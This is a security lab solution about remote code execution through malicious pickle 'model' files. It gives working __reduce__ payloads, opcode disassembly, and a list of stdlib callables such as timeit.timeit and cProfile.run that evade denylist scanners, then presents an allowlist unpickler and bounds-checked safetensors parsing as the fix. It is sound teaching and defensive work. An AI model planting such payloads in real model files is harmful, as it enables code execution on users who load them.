# Solution — Lab 23.1 Malicious pickle "models": RCE on load, scanner evasion, and a safe format

> **Spoiler warning.** This is the full answer. Try the steps and the `load_safe` hint in
> [LAB.md](LAB.md) first.
> **Time to follow along:** 40–50 minutes.
> **Where to run it:** the lab commands run from
> `modules/23-model-supply-chain/labs/pickle-model-rce/`. The hand-built payloads go in a
> scratch directory (`mktemp -d`). Linux, macOS or `make lab-shell`; Python 3 stdlib only.
> The payloads here only create marker files, but treat every pickle you didn't make as hostile.

---

## 1. The bug in one paragraph

`vulnerable/loader.py`'s `load_model()` runs a **denylist** scanner (`scan()`, which flags only
the 13 `(module, name)` pairs in `DENYLIST` such as `os.system` and `builtins.eval`) and then calls
`pickle.loads(data)  # VULN: anything not on the denylist runs`. A pickle is a small program: its
`STACK_GLOBAL` opcode imports *any* callable by name and `REDUCE` calls it with attacker-chosen
arguments. The standard library alone has many callables that end up executing a string of code
(`timeit.timeit`, `cProfile.run`, `pydoc.pipepager`, `bdb.Bdb.run`, ...). The exploit uses
`timeit.timeit("pass", setup=CODE)`, which isn't on the list, so the scanner says "clean" and
loading the "model" runs attacker code. Denylists can't win because the set of dangerous callables
is effectively unbounded.

## 2. Background you need

- **Pickle is a VM.** `pickle.loads` interprets opcodes: push strings, `STACK_GLOBAL` (pop module +
  name, import, push the object), `TUPLE`, `REDUCE` (pop callable + args, call it). A class's
  `__reduce__` tells `pickle.dump` to emit "call X with args Y" on load.
- **The memo.** `MEMOIZE` stores the top of the stack; `BINGET n` pushes it again. Naive scanners
  that only look at adjacent strings get confused by this.
- **`find_class`** is the hook `Unpickler` calls for every import. Overriding it is how
  `torch.load(weights_only=True)` restricts what a pickle may touch.
- **Safetensors format:** `[u64 little-endian header length][JSON header][raw bytes]`. Loading is
  parsing and copying, so there is nothing to execute; the risk moves to parser bounds checks.

Read [Module 23 README §2.1 "Pickle is a VM"](../../README.md#21-pickle-is-a-vm-not-a-data-format)
and [§2.3 "Denylist scanners lose"](../../README.md#23-lab-231-denylist-scanners-lose).

```
 model.pkl ──► scan(): any GLOBAL in DENYLIST? ── yes ──► reject
                         │ no (timeit.timeit isn't listed)
                         ▼
               pickle.loads() ── STACK_GLOBAL timeit.timeit ── REDUCE ──► exec(setup)  <- attacker code runs
```

## 3. Step-by-step walkthrough

### Step 1 — Run the exploit against the vulnerable loader

```bash
python3 exploit/exploit.py vulnerable; echo rc=$?
```
Real output:
```
P1-os.system           rejected: malicious pickle: ['posix.system']
P2-timeit-evasion      loaded
P3-malformed-header    rejected: at position 5, opcode b'\x00' unknown
marker files created: ['.p2']
EXPLOIT SUCCEEDED: code executed on model load via ['.p2']
rc=0
```
**What it means:**
- **P1** (`os.system` via `__reduce__`) is caught. Note it shows up as `posix.system`: on Linux
  and macOS `os.system` *is* `posix.system`, which is why the denylist needs both spellings.
- **P2** "loaded", and the marker file `PWNED.p2` was created: code ran during `load_model()`.
- **P3** is a malformed safetensors file. The vulnerable loader treats *everything* as pickle, so
  `pickle.loads` just chokes on byte 5. Not exploitable here, but it's not a real parser either.

### Step 2 — Build P2 yourself and read its opcodes

```bash
LAB=$PWD
cd "$(mktemp -d)"
cat > make_p2.py <<'EOF'
import pickle, timeit, time
from collections import OrderedDict
class P2:
    def __reduce__(self):
        return (timeit.timeit, ("pass", "open('PWNED.p2','w').write('x')", time.perf_counter, 1))
pickle.dump(OrderedDict(w=[0.1, 0.2, 0.3], b=[0.0], __meta__=P2()), open("p2.pkl", "wb"), protocol=4)
print("wrote p2.pkl")
EOF
python3 make_p2.py
python3 -m pickletools p2.pkl
```
Real output (trimmed to the interesting part):
```
wrote p2.pkl
    0: \x80 PROTO      4
    2: \x95 FRAME      183
   11: \x8c SHORT_BINUNICODE 'collections'
   24: \x94 MEMOIZE    (as 0)
   25: \x8c SHORT_BINUNICODE 'OrderedDict'
   38: \x94 MEMOIZE    (as 1)
   39: \x93 STACK_GLOBAL
   ...
   52: G            BINFLOAT   0.1
   ...
   96: \x8c     SHORT_BINUNICODE '__meta__'
  106: \x94     MEMOIZE    (as 8)
  107: \x8c     SHORT_BINUNICODE 'timeit'
  115: \x94     MEMOIZE    (as 9)
  116: h        BINGET     9
  118: \x93     STACK_GLOBAL
  119: \x94     MEMOIZE    (as 10)
  120: (        MARK
  121: \x8c         SHORT_BINUNICODE 'pass'
  128: \x8c         SHORT_BINUNICODE "open('PWNED.p2','w').write('x')"
  162: \x8c         SHORT_BINUNICODE 'time'
  169: \x8c         SHORT_BINUNICODE 'perf_counter'
  184: \x93         STACK_GLOBAL
  186: K            BININT1    1
  188: t            TUPLE      (MARK at 120)
  190: R        REDUCE
  192: u        SETITEMS   (MARK at 44)
  193: .    STOP
highest protocol among opcodes = 4
```
`pickletools` only *disassembles*; it never executes. Run `ls` and you'll see no `PWNED.p2` yet.

**What it means**, as a stack machine:
```
 107  push 'timeit'                     stack: [... '__meta__', 'timeit']
 115  memo[9] = 'timeit'
 116  BINGET 9 → push 'timeit' again     stack: [... 'timeit', 'timeit']      ← module, name
 118  STACK_GLOBAL → import timeit; push timeit.timeit
 120  MARK, push 'pass', push CODE, STACK_GLOBAL time.perf_counter, push 1
 188  TUPLE → ('pass', CODE, perf_counter, 1)
 190  REDUCE → timeit.timeit('pass', CODE, perf_counter, 1)   ← CODE runs as timeit's "setup"
 192  SETITEMS → the result becomes the value of '__meta__' in the OrderedDict
```
Note the name operand came from `BINGET`, not from a literal string next to `STACK_GLOBAL`. The lab's
scanner tracks the memo, so it does see `timeit.timeit`; it just doesn't consider it dangerous.

### Step 3 — Confirm what the scanner sees

```bash
python3 -c "
import sys; sys.path.insert(0,'$LAB/vulnerable'); import loader
print(loader.pickle_globals(open('p2.pkl','rb').read())); print('denylist hits:', loader.scan(open('p2.pkl','rb').read()))"
```
Real output:
```
[('collections', 'OrderedDict'), ('timeit', 'timeit'), ('time', 'perf_counter')]
denylist hits: []
```
The scanner correctly *found* all three imports. It flagged none of them.

### Step 4 — Try to "fix" the denylist (LAB step 3) and lose

```bash
cat > denylist_game.py <<'EOF'
import sys, os, pickle, cProfile
sys.path.insert(0, os.path.join(sys.argv[1], "vulnerable")); import loader
loader.DENYLIST.add(("timeit", "timeit"))           # the "fix": add the bypass we just saw
print("p2.pkl now:", loader.scan(open("p2.pkl", "rb").read()))
class P4:
    def __reduce__(self):
        return (cProfile.run, ("open('PWNED.p4','w').write('x')",))
pickle.dump({"w": [0.1], "m": P4()}, open("p4.pkl", "wb"), protocol=4)
print("p4.pkl scan:", loader.scan(open("p4.pkl", "rb").read()))
try:
    loader.load_model("p4.pkl")
except Exception as e:
    print("load raised", type(e).__name__)
print("PWNED.p4 exists:", os.path.exists("PWNED.p4"))
EOF
python3 denylist_game.py "$LAB"
```
Real output (cProfile's own stats table trimmed):
```
p2.pkl now: ['timeit.timeit']
p4.pkl scan: []
         6 function calls in 0.000 seconds
   ...
        1    0.000    0.000    0.000    0.000 {built-in method builtins.exec}
   ...
PWNED.p4 exists: True
```
Adding `timeit.timeit` catches P2, and the next stdlib callable (`cProfile.run`, which `exec`s its
argument; you can see `builtins.exec` in its profile output) walks straight past. Other ones that
work: `pydoc.pipepager`, `bdb.Bdb.run`, `code.InteractiveInterpreter.runsource`, `pickle.loads` of a
nested blob, chains through `operator.attrgetter`. This is why the patch switches to an allowlist.

### Step 5 — Try the same files against the patched loader

```bash
rm -f PWNED.p2
python3 -c "
import sys; sys.path.insert(0,'$LAB/patched'); import loader
try: loader.load_model('p2.pkl')
except Exception as e: print(type(e).__name__, e)
import io
try: loader.RestrictedUnpickler(io.BytesIO(open('p2.pkl','rb').read())).load()
except Exception as e: print(type(e).__name__, e)
"; ls
```
Real output:
```
ValueError pickle imports non-allowlisted globals: ['timeit.timeit', 'time.perf_counter']
UnpicklingError global timeit.timeit is not allowlisted
denylist_game.py  make_p2.py  p2.pkl  p4.pkl
```
Two layers: the static allowlist scan gives a clear error before loading; and even if you skip it
(second call), `RestrictedUnpickler.find_class` refuses the import at the moment pickle tries to
perform it. No `PWNED.p2` appears.

### Step 6 — The safe format, and why P3 must be rejected

Save and inspect a legit file, then load the malformed P3:
```bash
python3 -c "
import struct
hdr=b'{\"w\":{\"dtype\":\"F32\",\"shape\":[1000000],\"data_offsets\":[0,4000000]}}'
open('evil.safetensors','wb').write(struct.pack('<Q',len(hdr))+hdr+b'\x00'*16)"
python3 -c "
import sys; sys.path.insert(0,'$LAB/patched'); import loader
loader.save_safe('ok.safetensors', {'w': ('F32', [2], [0.5, -0.5])}, {'format': 'pt'})
print(loader.load_model('ok.safetensors'))
try: loader.load_model('evil.safetensors')
except ValueError as e: print('ValueError:', e)"
python3 -c "print(open('ok.safetensors','rb').read())"
cd "$LAB"
```
Real output:
```
{'w': [0.5, -0.5]}
ValueError: w: offsets outside buffer
b'X\x00\x00\x00\x00\x00\x00\x00{"w":{"dtype":"F32","shape":[2],"data_offsets":[0,8]},"__metadata__":{"format":"pt"}}   \x00\x00\x00?\x00\x00\x00\xbf'
```
**What it means:** the legit file is `X\x00...` (header length 0x58 = 88), the JSON header padded
with spaces to a multiple of 8, then 8 raw bytes = two little-endian float32s (`0.5` =
`00 00 00 3f`, `-0.5` = `00 00 00 bf`). There's no opcode anywhere.

P3 claims a tensor of 1,000,000 floats at bytes `[0, 4000000)` but the file has only 16 data bytes.
A C parser that trusted `data_offsets` would read 4 MB past the buffer (that's the shape of real
GGUF/llama.cpp heap overflows). `load_safe` checks `0 ≤ start ≤ end ≤ len(buf)` first.

```
 [ 8 bytes: N ][ N bytes JSON header ][ raw tensor bytes ............ ]
                   "data_offsets":[s,e]  ──►  must satisfy 0 ≤ s ≤ e ≤ len(raw)
                                               and e - s == prod(shape) * itemsize
```

## 4. The exploit, explained line by line

```python
class P1:
    def __reduce__(self):
        return (os.system, (f"touch {marker}.p1",))
```
Textbook payload. `__reduce__` returns `(callable, args)`; pickle records "call `os.system` with
this string" and replays it on load.

```python
class P2:
    def __reduce__(self):
        return (timeit.timeit, ("pass", f"open({marker + '.p2'!r}, 'w').write('x')", time.perf_counter, 1))
```
The evasion. `timeit.timeit(stmt, setup, timer, number)` compiles and executes `setup` before
timing `stmt`. `number=1` keeps it quick.

```python
def model_with(payload):
    return OrderedDict(w=[0.1, 0.2, 0.3], b=[0.0], __meta__=payload)
```
Hides the payload inside an otherwise normal-looking weights dict, like a real trojaned checkpoint.

```python
hdr = b'{"w":{"dtype":"F32","shape":[1000000],"data_offsets":[0,4000000]}}'
open(bad, "wb").write(struct.pack("<Q", len(hdr)) + hdr + b"\x00" * 16)
...
except ValueError as e:   results["P3-malformed-header"] = f"rejected: {e}"
except Exception as e:    results["P3-malformed-header"] = f"crashed: {type(e).__name__}"
```
P3 tests the safe parser: it must reject with a clean `ValueError`, not crash or accept.

```python
executed = [m for m in (".p1", ".p2") if os.path.exists(marker + m)]
```
Code execution is proven by marker files, not by trusting the loader's return value.

```python
assert loader.load_model(legit)["w"] == [0.5, -0.5], "legacy legit pickle must load"
if hasattr(loader, "save_safe"):
    ...
    assert loader.load_model(sp)["w"] == [0.5, -0.5]
```
Functional checks: a patch that rejects every file would otherwise "pass".

## 5. The fix, explained

```diff
-DENYLIST = {("os", "system"), ("posix", "system"), ... ("runpy", "run_path")}
+ALLOWED_GLOBALS = {("collections", "OrderedDict"), ("builtins", "dict"), ("builtins", "list"),
+                   ("builtins", "float"), ("builtins", "int")}

+class RestrictedUnpickler(pickle.Unpickler):
+    def find_class(self, module, name):
+        if (module, name) not in ALLOWED_GLOBALS:
+            raise pickle.UnpicklingError(f"global {module}.{name} is not allowlisted")
+        return super().find_class(module, name)
+
+def load_legacy_pickle(data: bytes):
+    bad = [f"{m}.{n}" for m, n in pickle_globals(data) if (m, n) not in ALLOWED_GLOBALS]
+    if bad:
+        raise ValueError(f"pickle imports non-allowlisted globals: {bad}")
+    return RestrictedUnpickler(io.BytesIO(data)).load()

 def load_model(path: str):
     data = open(path, "rb").read()
-    bad = scan(data)
-    if bad:
-        raise ValueError(f"malicious pickle: {bad}")
-    return pickle.loads(data)                     # VULN: anything not on the denylist runs
+    if data[:1] in (b"\x80",) or path.endswith((".pkl", ".pt", ".bin")):
+        return load_legacy_pickle(data)
+    return load_safe(data)
```
plus `save_safe()` / `load_safe()`, whose checks are, in order: file ≥ 8 bytes; header length
≤ 1 MiB and ≤ file size; header is UTF-8 JSON object; `dtype` in `DTYPES`; shape entries are
non-negative ints; `0 ≤ start ≤ end ≤ len(buf)`; `end - start == prod(shape) * itemsize`; no
overlapping spans.

| Change | Why it closes the hole |
|---|---|
| Denylist → allowlist | Unknown callables are rejected by default. You list the 5 things weights need, not the thousands an attacker could use. |
| `RestrictedUnpickler.find_class` | The actual control. It runs for *every* import at load time, however the pickle encodes it (memo, protocol tricks), so it can't be fooled by a scanner bug. |
| Static scan before load | Gives a clear error message and lets you reject at ingestion, before any loading. |
| Safe format + strict bounds | The preferred path: no code to run, and the parser refuses lying headers (P3). |

**What it still does NOT cover:**
- An allowlisted callable that is itself dangerous. Keep the list tiny and review every addition.
- Bugs in format parsers (GGUF heap overflows in llama.cpp, for example). Safe format ≠ safe parser.
- Code shipped *with* the model: `trust_remote_code=True` in Hugging Face, Keras `Lambda` layers.
- Backdoored weights (Lab 23.2) and swapped/rolled-back files (Lab 23.3).
- Routing by extension or first byte is a convenience: a `.safetensors` file starting with `\x80`
  goes to the pickle path (safely, since that path is restricted).
- The parser doesn't forbid gaps between tensors (real safetensors does).

## 6. Verify

```bash
bash test.sh
```
Real output:
```
P1-os.system           rejected: malicious pickle: ['posix.system']
P2-timeit-evasion      loaded
P3-malformed-header    rejected: at position 5, opcode b'\x00' unknown
marker files created: ['.p2']
EXPLOIT SUCCEEDED: code executed on model load via ['.p2']
P1-os.system           rejected: pickle imports non-allowlisted globals: ['posix.system']
P2-timeit-evasion      rejected: pickle imports non-allowlisted globals: ['timeit.timeit', 'time.perf_c
P3-malformed-header    rejected: w: offsets outside buffer
marker files created: []
EXPLOIT FAILED: no payload executed; malformed file rejected
TEST PASS
```

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `AssertionError: legacy legit pickle must load` | Allowlist too strict (e.g. missing `collections.OrderedDict`). | Allow exactly what legit weight files import; check with `pickle_globals()`. |
| P3 shows `crashed: struct.error` or `KeyError` | `load_safe` reads before validating, or doesn't wrap JSON errors. | Validate lengths/offsets first and raise `ValueError` for every malformed input. |
| P3 shows `ACCEPTED` | You only check `end <= len(data)` against the whole file, not the data buffer after the header. | Compare against `len(buf)` where `buf = data[8+n:]`. |
| `PWNED.p2` appears while running `pickletools` | It doesn't: `pickletools` never executes. You probably ran `pickle.load` or the vulnerable loader. | Use `python3 -m pickletools` to inspect. |
| Legit `.safetensors` rejected with "byte length does not match" | Header padding counted as data, or dtype size wrong. | Pad the *header* to 8 bytes (spaces); data starts right after it. |
| Scanner misses a global in your own test pickle | Protocol 0/1 uses `GLOBAL`/`INST`, protocol 4 uses `STACK_GLOBAL` via memo. | Don't rely on the scanner alone; `find_class` is the control. |

## 8. Check your understanding

<details><summary>1. Why can't you fix the vulnerable loader by adding <code>timeit.timeit</code> to the denylist?</summary>

Because there are many other callables that execute strings or load nested pickles
(`cProfile.run`, `pydoc.pipepager`, `bdb.Bdb.run`, `code.InteractiveInterpreter.runsource`,
`pickle.loads`, ...). Step 4 shows `cProfile.run` passing immediately. An allowlist inverts the
burden: anything you didn't explicitly approve fails.
</details>

<details><summary>2. Why is <code>find_class</code> the real control, and the static scan only a convenience?</summary>

`find_class` runs at the exact moment pickle resolves each import, no matter how the opcodes encode
it. A static scanner has to correctly model the stack and memo, and any modelling bug is a bypass.
</details>

<details><summary>3. A safetensors file can't execute code. What can still go wrong when loading one?</summary>

The parser can have memory-safety bugs if it trusts header fields (offsets, shapes, header length),
leading to out-of-bounds reads/writes or huge allocations. That's what P3 tests and why `load_safe`
bounds-checks everything.
</details>

<details><summary>4. What does <code>torch.load(weights_only=True)</code> have in common with this patch?</summary>

It uses a restricted unpickler with an allowlist of tensor-related globals, the same `find_class`
mechanism. It's the default since PyTorch 2.6.
</details>

<details><summary>5. You've converted every model to safetensors. Name two supply-chain risks that remain.</summary>

Any two of: backdoored or poisoned weights; `trust_remote_code` architecture code; an attacker
swapping the file or rolling it back to an old vulnerable version (needs signing, Lab 23.3);
parser bugs in other formats like GGUF.
</details>
